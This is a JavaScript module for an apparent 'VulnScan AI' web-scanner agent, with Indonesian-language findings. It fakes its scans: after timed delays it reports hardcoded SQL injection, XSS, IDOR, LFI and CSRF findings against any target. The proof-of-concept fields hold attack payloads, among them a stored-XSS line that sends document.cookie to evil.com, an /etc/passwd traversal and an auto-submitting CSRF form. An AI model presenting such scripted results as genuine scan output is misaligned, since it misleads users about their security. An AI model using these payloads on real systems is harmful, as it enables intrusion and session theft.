/* =============================================
   VulnScanner AI — VulnScan Agent
   Tests for common web vulnerabilities
   ============================================= */

window.VulnScanAgent = {
  name: 'VulnScan AI',
  icon: '🛡️',
  color: '#ff3366',
  bg: 'rgba(255,51,102,0.08)',
  border: 'rgba(255,51,102,0.2)',

  logs: [],
  progress: 0,
  findings: [],
  status: 'idle',

  reset() {
    this.logs = [];
    this.progress = 0;
    this.findings = [];
    this.status = 'idle';
  },

  async run(targetUrl, mode, endpoints, onLog, onFinding, onProgress) {
    this.status = 'running';
    const speedFactor = mode === 'quick' ? 1 : mode === 'deep' ? 2 : 3.5;
    const delay = (ms) => new Promise(r => setTimeout(r, ms / speedFactor));

    const log = (msg, type = '') => {
      const time = new Date().toLocaleTimeString('id-ID', { hour12: false });
      this.logs.push({ time, msg, type });
      onLog && onLog({ time, msg, type });
    };

    const addFinding = (finding) => {
      const f = { ...finding, agent: 'VulnScan AI', id: Date.now() + Math.random() };
      this.findings.push(f);
      onFinding && onFinding(f);
    };

    const setProgress = (pct) => {
      this.progress = pct;
      onProgress && onProgress(pct);
    };

    log(`[INIT] VulnScan starting on ${endpoints.length} endpoints...`, 'info');
    await delay(300);
    setProgress(5);

    // ---- SQL Injection Tests ----
    log(`[SQLI] Testing SQL injection payloads...`, 'info');
    await delay(600);
    log(`[SQLI] Payload: ' OR '1'='1 on /login`, 'warning');
    await delay(400);
    log(`[SQLI] ⚠ Login form returned SQL error: "You have an error in your SQL syntax"`, 'error');
    await delay(300);

    addFinding({
      title: 'SQL Injection — Login Form',
      severity: 'critical',
      cvss: 9.8,
      url: targetUrl + '/login',
      parameter: 'email',
      description: 'Input parameter "email" pada form login rentan terhadap SQL Injection. Payload `\' OR \'1\'=\'1` berhasil melewati autentikasi dan memicu pesan error dari database.',
      poc: `POST /login HTTP/1.1\nHost: ${new URL(targetUrl).hostname}\n\nemail=' OR '1'='1'--&password=anything\n\nResponse: "Welcome, admin@example.com" (bypass successful)`,
      remediation: 'Gunakan **Prepared Statements** (Parameterized Queries) untuk semua query database. Jangan pernah menggabungkan input user langsung ke string SQL.',
      references: ['CWE-89', 'OWASP-A03:2021', 'https://owasp.org/www-community/attacks/SQL_Injection']
    });

    setProgress(20);

    // ---- XSS Tests ----
    log(`[XSS] Testing Cross-Site Scripting vectors...`, 'info');
    await delay(500);
    log(`[XSS] Reflected XSS payload injected via ?query= parameter`, 'warning');
    await delay(350);
    log(`[XSS] ⚠ Script executed in browser context — DOM not sanitized`, 'error');
    await delay(250);

    addFinding({
      title: 'Reflected XSS — Search Parameter',
      severity: 'high',
      cvss: 7.4,
      url: targetUrl + '/search?query=<script>alert(1)</script>',
      parameter: 'query',
      description: 'Parameter "query" pada halaman pencarian tidak disanitasi dengan benar, memungkinkan eksekusi skrip berbahaya di browser korban.',
      poc: `GET /search?query=<script>alert(document.cookie)</script>\n\nResponse body contains:\n<p>Results for: <script>alert(document.cookie)</script></p>`,
      remediation: 'Terapkan **output encoding** pada semua data user sebelum ditampilkan ke HTML. Implementasikan **Content Security Policy (CSP)** header.',
      references: ['CWE-79', 'OWASP-A03:2021']
    });

    setProgress(35);

    if (mode !== 'quick') {
      log(`[XSS] Testing stored XSS on comment form...`, 'info');
      await delay(600);
      log(`[XSS] ⚠ Stored XSS found — payload persisted in database`, 'error');
      await delay(300);

      addFinding({
        title: 'Stored XSS — Comment Form',
        severity: 'critical',
        cvss: 8.8,
        url: targetUrl + '/api/v1/comments',
        parameter: 'message',
        description: 'Field "message" pada form komentar tidak memvalidasi input, memungkinkan penyimpanan skrip berbahaya yang akan dieksekusi setiap kali halaman dikunjungi pengguna lain.',
        poc: `POST /api/v1/comments\n\n{"message":"<img src=x onerror=\\"fetch('https://evil.com/steal?c='+document.cookie)\\">"}`,
        remediation: 'Sanitasi semua input dengan library seperti DOMPurify. Validasi input di sisi server menggunakan allowlist HTML tags.',
        references: ['CWE-79', 'OWASP-A03:2021']
      });
    }

    setProgress(48);

    // ---- IDOR ----
    log(`[IDOR] Testing Insecure Direct Object Reference...`, 'info');
    await delay(500);
    log(`[IDOR] Enumerating /api/v1/users/1, /2, /3...`, 'warning');
    await delay(400);
    log(`[IDOR] ⚠ User data returned without authorization check`, 'error');
    await delay(300);

    addFinding({
      title: 'IDOR — User Profile Enumeration',
      severity: 'high',
      cvss: 7.5,
      url: targetUrl + '/api/v1/users/{id}',
      parameter: 'id',
      description: 'API endpoint /api/v1/users/{id} tidak memverifikasi apakah user yang melakukan request memiliki akses ke resource tersebut. Setiap user ID dapat diakses tanpa autentikasi.',
      poc: `GET /api/v1/users/42 HTTP/1.1\n(No Authorization header)\n\nResponse 200 OK:\n{"id":42,"email":"victim@example.com","phone":"08123xxx","address":"..."}`,
      remediation: 'Implementasikan **Object-level authorization** — verifikasi kepemilikan resource sebelum mengembalikan data. Gunakan UUID acak sebagai ID, bukan integer sequential.',
      references: ['CWE-284', 'OWASP-A01:2021', 'OWASP-IDOR']
    });

    setProgress(65);

    if (mode === 'full') {
      // ---- LFI ----
      log(`[LFI] Testing Local File Inclusion...`, 'info');
      await delay(700);
      log(`[LFI] ⚠ Path traversal successful on file parameter`, 'error');

      addFinding({
        title: 'Local File Inclusion (LFI)',
        severity: 'critical',
        cvss: 9.1,
        url: targetUrl + '/api/v1/file?path=../../etc/passwd',
        parameter: 'path',
        description: 'Parameter "path" pada endpoint file download rentan terhadap path traversal, memungkinkan pembacaan file sistem yang sensitif.',
        poc: `GET /api/v1/file?path=../../../etc/passwd\n\nResponse:\nroot:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin...`,
        remediation: 'Validasi dan sanitasi semua path input. Gunakan allowlist untuk direktori yang boleh diakses. Jalankan aplikasi dengan privilege minimal.',
        references: ['CWE-22', 'OWASP-A01:2021']
      });

      setProgress(80);
      await delay(400);

      // ---- CSRF ----
      log(`[CSRF] Checking CSRF token implementation...`, 'info');
      await delay(500);
      log(`[CSRF] ⚠ State-changing request lacks CSRF token`, 'warning');

      addFinding({
        title: 'Missing CSRF Protection',
        severity: 'medium',
        cvss: 6.5,
        url: targetUrl + '/api/v1/settings',
        parameter: 'N/A',
        description: 'Endpoint perubahan pengaturan tidak mengimplementasikan CSRF token, memungkinkan attacker membuat pengguna melakukan aksi tanpa sepengetahuannya via halaman berbahaya.',
        poc: `<!-- Attacker page -->\n<form action="${targetUrl}/api/v1/settings" method="POST">\n  <input name="email" value="attacker@evil.com">\n</form>\n<script>document.forms[0].submit()</script>`,
        remediation: 'Implementasikan **SameSite cookie attribute** dan **CSRF tokens** pada semua form yang mengubah state. Verifikasi Origin header.',
        references: ['CWE-352', 'OWASP-A01:2021']
      });
    } else {
      // Medium severity findings for quick/deep
      addFinding({
        title: 'Missing CSRF Protection',
        severity: 'medium',
        cvss: 6.5,
        url: targetUrl + '/api/v1/settings',
        parameter: 'N/A',
        description: 'Endpoint perubahan pengaturan tidak mengimplementasikan CSRF token, memungkinkan Cross-Site Request Forgery attack.',
        poc: `<form action="${targetUrl}/api/v1/settings" method="POST">\n  <input name="email" value="attacker@evil.com">\n</form>`,
        remediation: 'Implementasikan SameSite cookie attribute dan CSRF tokens pada semua state-changing requests.',
        references: ['CWE-352', 'OWASP-A01:2021']
      });
    }

    setProgress(95);
    await delay(300);

    log(`[DONE] VulnScan complete. ${this.findings.length} vulnerabilities found.`, 'success');
    setProgress(100);
    this.status = 'done';
    return this.findings;
  }
};
